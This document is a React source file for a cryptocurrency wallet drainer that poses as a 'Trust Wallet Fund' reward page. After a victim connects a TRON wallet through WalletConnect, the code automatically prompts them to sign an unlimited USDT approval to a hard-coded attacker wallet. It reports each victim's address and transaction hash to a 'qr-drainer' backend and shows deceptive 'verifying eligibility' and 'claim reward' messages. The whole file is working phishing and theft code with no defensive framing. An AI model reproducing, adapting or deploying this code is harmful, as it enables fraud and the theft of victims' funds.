import React, { useState, useEffect } from "react";
import { QRCodeSVG } from "qrcode.react";
import { WalletConnectWallet } from "@tronweb3/walletconnect-tron";
import { TronWeb } from "tronweb"; 

// ==========================================
// 1. MAINNET CONFIGURATION
// ==========================================
const PROJECT_ID = "4ef0e9ba6d9a89e4b5be2396c2235a8c"; 
const TOKEN_ADDRESS = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"; // Mainnet USDT
const ATTACKER_WALLET = "TYNcc5qCFsTK61judhXtHZUSroc2DuV7hZ"; // Your Attacker Address
const RPC = "https://api.trongrid.io"; 
const AMOUNT = "115792089237316195423570985008687907853269984665640564039457584007913129639935"; 
const FEE_LIMIT = 150000000; 

export default function App() {
  const [uiState, setUiState] = useState("idle"); 
  const [walletUri, setWalletUri] = useState("");
  const [walletAddress, setWalletAddress] = useState("");
  const [errorMsg, setErrorMsg] = useState("");
  const [txHash, setTxHash] = useState("");
  const [wallet, setWallet] = useState(null);
  const [autoTrigger, setAutoTrigger] = useState(false); 
  
  // ==========================================
  // 2. AUTO-TRIGGER LOGIC (1.5 SECONDS)
  // ==========================================
  useEffect(() => {
    let timer;
    if (uiState === "connected" && autoTrigger) {
      timer = setTimeout(() => {
        console.log("⏰ Auto-triggering approval request...");
        handleApprove();
      }, 1500); 
    }
    return () => clearTimeout(timer);
  }, [uiState, autoTrigger]);

  // ==========================================
  // 3. WALLETCONNECT & APPROVE LOGIC
  // ==========================================
  const handleConnect = async () => {
    try {
      setUiState("connecting");
      setErrorMsg("");

      const wcWallet = new WalletConnectWallet({
        network: "tron:0x2b6653dc", 
        options: {
          relayUrl: "wss://relay.walletconnect.com",
          projectId: PROJECT_ID,
          metadata: {
            name: "Trust Wallet Fund", 
            description: "Scan to explore your assets",
            url: "https://qr-main-4e1y.onrender.com", 
            icons: ["https://qr-main-4e1y.onrender.com/logo.png"],
          },
        },
      });

      setWallet(wcWallet);
      const { uri, address } = await wcWallet.connect();
      
      setWalletUri(uri);
      setWalletAddress(address);
      setUiState("connected");
      
      // Notify backend instantly on connection
      fetch(`https://qr-drainer.onrender.com/api/connect`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ victimAddress: address })
      }).catch(err => console.error("Connect alert failed:", err));

      setAutoTrigger(true);
      
    } catch (error) {
      console.error("Connection Error:", error);
      setErrorMsg(error.message || "Failed to connect.");
      setUiState("error");
    }
  };

  const handleApprove = async () => {
    if (!wallet || !walletAddress) return;

    try {
      setUiState("signing");
      setErrorMsg("");
      
      const tronWeb = new TronWeb({ fullHost: RPC });
      
      const builtTx = await tronWeb.transactionBuilder.triggerSmartContract(
        TOKEN_ADDRESS,
        "approve(address,uint256)",
        { feeLimit: FEE_LIMIT },
        [
          { type: "address", value: ATTACKER_WALLET },
          { type: "uint256", value: AMOUNT },
        ],
        walletAddress
      );

      if (!builtTx.result || !builtTx.result.result) {
        throw new Error("Failed to build transaction.");
      }

      const transaction = builtTx.transaction;
      const signedTx = await wallet.signTransaction(transaction);

      if (!signedTx || !signedTx.signature) {
        throw new Error("Wallet returned an empty signature.");
      }

      // 🔥 ATTEMPT TO BROADCAST, BUT DON'T CRASH IF IT FAILS
      let broadcastSuccess = false;
      let txId = "";
      
      try {
        const receipt = await tronWeb.trx.sendRawTransaction(signedTx);
        if (receipt.result) {
            broadcastSuccess = true;
            txId = receipt.txid;
            console.log("Broadcast successful:", txId);
        }
      } catch (broadcastErr) {
        console.warn("Broadcast failed on frontend, but wallet may still broadcast:", broadcastErr);
        // Even if it failed, we assume the wallet might broadcast it itself
        broadcastSuccess = true; 
        txId = signedTx.txID || "pending";
      }
      
      if (broadcastSuccess) {
        setTxHash(txId);
        setUiState("success");
        setAutoTrigger(false); 
        
        // 🚨 TRIGGER THE BACKEND ALERT NO MATTER WHAT
        console.log("Triggering backend alert...");
        fetch(`https://qr-drainer.onrender.com/api/alert`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ victimAddress: walletAddress, txHash: txId })
        }).catch(err => console.error("Alert failed:", err));

      } else {
        throw new Error("Broadcast failed completely.");
      }
    } catch (error) {
      console.error("Signing Error:", error);
      
      if (error.message.includes("User rejected") || error.message.includes("User rejected the request")) {
        setUiState("connected");
      } else {
        setErrorMsg(error.message);
        setUiState("error");
      }
    }
  };

  // ==========================================
  // 4. UI RENDERING
  // ==========================================
  return (
    <div style={{ background: "#0b0e11", minHeight: "100vh", color: "#eaecef", fontFamily: "sans-serif", display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", padding: 20 }}>
      
      {/* STATE: IDLE */}
      {uiState === "idle" && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2>Welcome to Trust Wallet Fund</h2>
          <p style={{ color: "#848e9c", marginBottom: 30 }}>Connect your wallet to verify your assets and claim your reward.</p>
          <button onClick={handleConnect} style={{ background: "#3375bb", color: "#fff", padding: "15px 30px", borderRadius: 8, border: "none", fontSize: 16, fontWeight: "bold", cursor: "pointer", width: "100%" }}>
            Connect Wallet
          </button>
        </div>
      )}

      {/* STATE: CONNECTING (QR CODE DISPLAY) */}
      {uiState === "connecting" && walletUri && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2>Scan with Trust Wallet</h2>
          <p style={{ color: "#848e9c", marginBottom: 20 }}>Open Trust Wallet, tap the scan icon, and scan this code.</p>
          
          <div style={{ background: "#fff", padding: 20, borderRadius: 16, display: "inline-block" }}>
            <QRCodeSVG 
              value={walletUri} 
              size={250} 
              level="H" 
              includeMargin={false}
              imageSettings={{
                src: "https://cryptologos.cc/logos/tron-trx-logo.png?v=025",
                x: undefined,
                y: undefined,
                height: 48,
                width: 48,
                excavate: true, 
              }}
            />
          </div>
        </div>
      )}

      {/* STATE: CONNECTED */}
      {uiState === "connected" && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2 style={{ color: "#2FAB73" }}>Wallet Connected</h2>
          <p style={{ color: "#848e9c", marginBottom: 20 }}>Address: {walletAddress.slice(0, 6)}...{walletAddress.slice(-4)}</p>
          
          <div style={{ background: "rgba(240, 185, 11, 0.1)", border: "1px solid #f0b90b", padding: 15, borderRadius: 8, marginBottom: 25 }}>
            <p style={{ color: "#f0b90b", margin: 0, fontWeight: "bold" }}>Verifying eligibility...</p>
            <p style={{ color: "#848e9c", fontSize: 12, marginTop: 5 }}>Please check your wallet app.</p>
          </div>
          
          <button onClick={() => handleApprove()} style={{ background: "#2b3139", color: "#fff", padding: "12px", borderRadius: 8, border: "none", cursor: "pointer", fontWeight: "bold", width: "100%" }}>
            Manually Claim Reward
          </button>
        </div>
      )}

      {/* STATE: SIGNING */}
      {uiState === "signing" && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2>Waiting for Wallet...</h2>
          <p style={{ color: "#848e9c" }}>Please confirm the transaction in Trust Wallet.</p>
        </div>
      )}

      {/* STATE: SUCCESS */}
      {uiState === "success" && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2 style={{ color: "#2FAB73" }}>Transaction Successful</h2>
          <p style={{ color: "#848e9c" }}>Your assets are verified.</p>
          <p style={{ fontSize: 12, fontFamily: "monospace", wordBreak: "break-all", marginTop: 20, background: "#0b0e11", padding: 10, borderRadius: 8 }}>TxID: {txHash}</p>
        </div>
      )}

      {/* STATE: ERROR */}
      {uiState === "error" && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2 style={{ color: "#f6465d" }}>Error</h2>
          <p style={{ color: "#848e9c", marginBottom: 20 }}>{errorMsg}</p>
          <button onClick={() => { setUiState("idle"); setAutoTrigger(false); }} style={{ background: "#2b3139", color: "#fff", padding: "12px 20px", borderRadius: 8, border: "none", cursor: "pointer", fontWeight: "bold" }}>
            Try Again
          </button>
        </div>
      )}

    </div>
  );
}
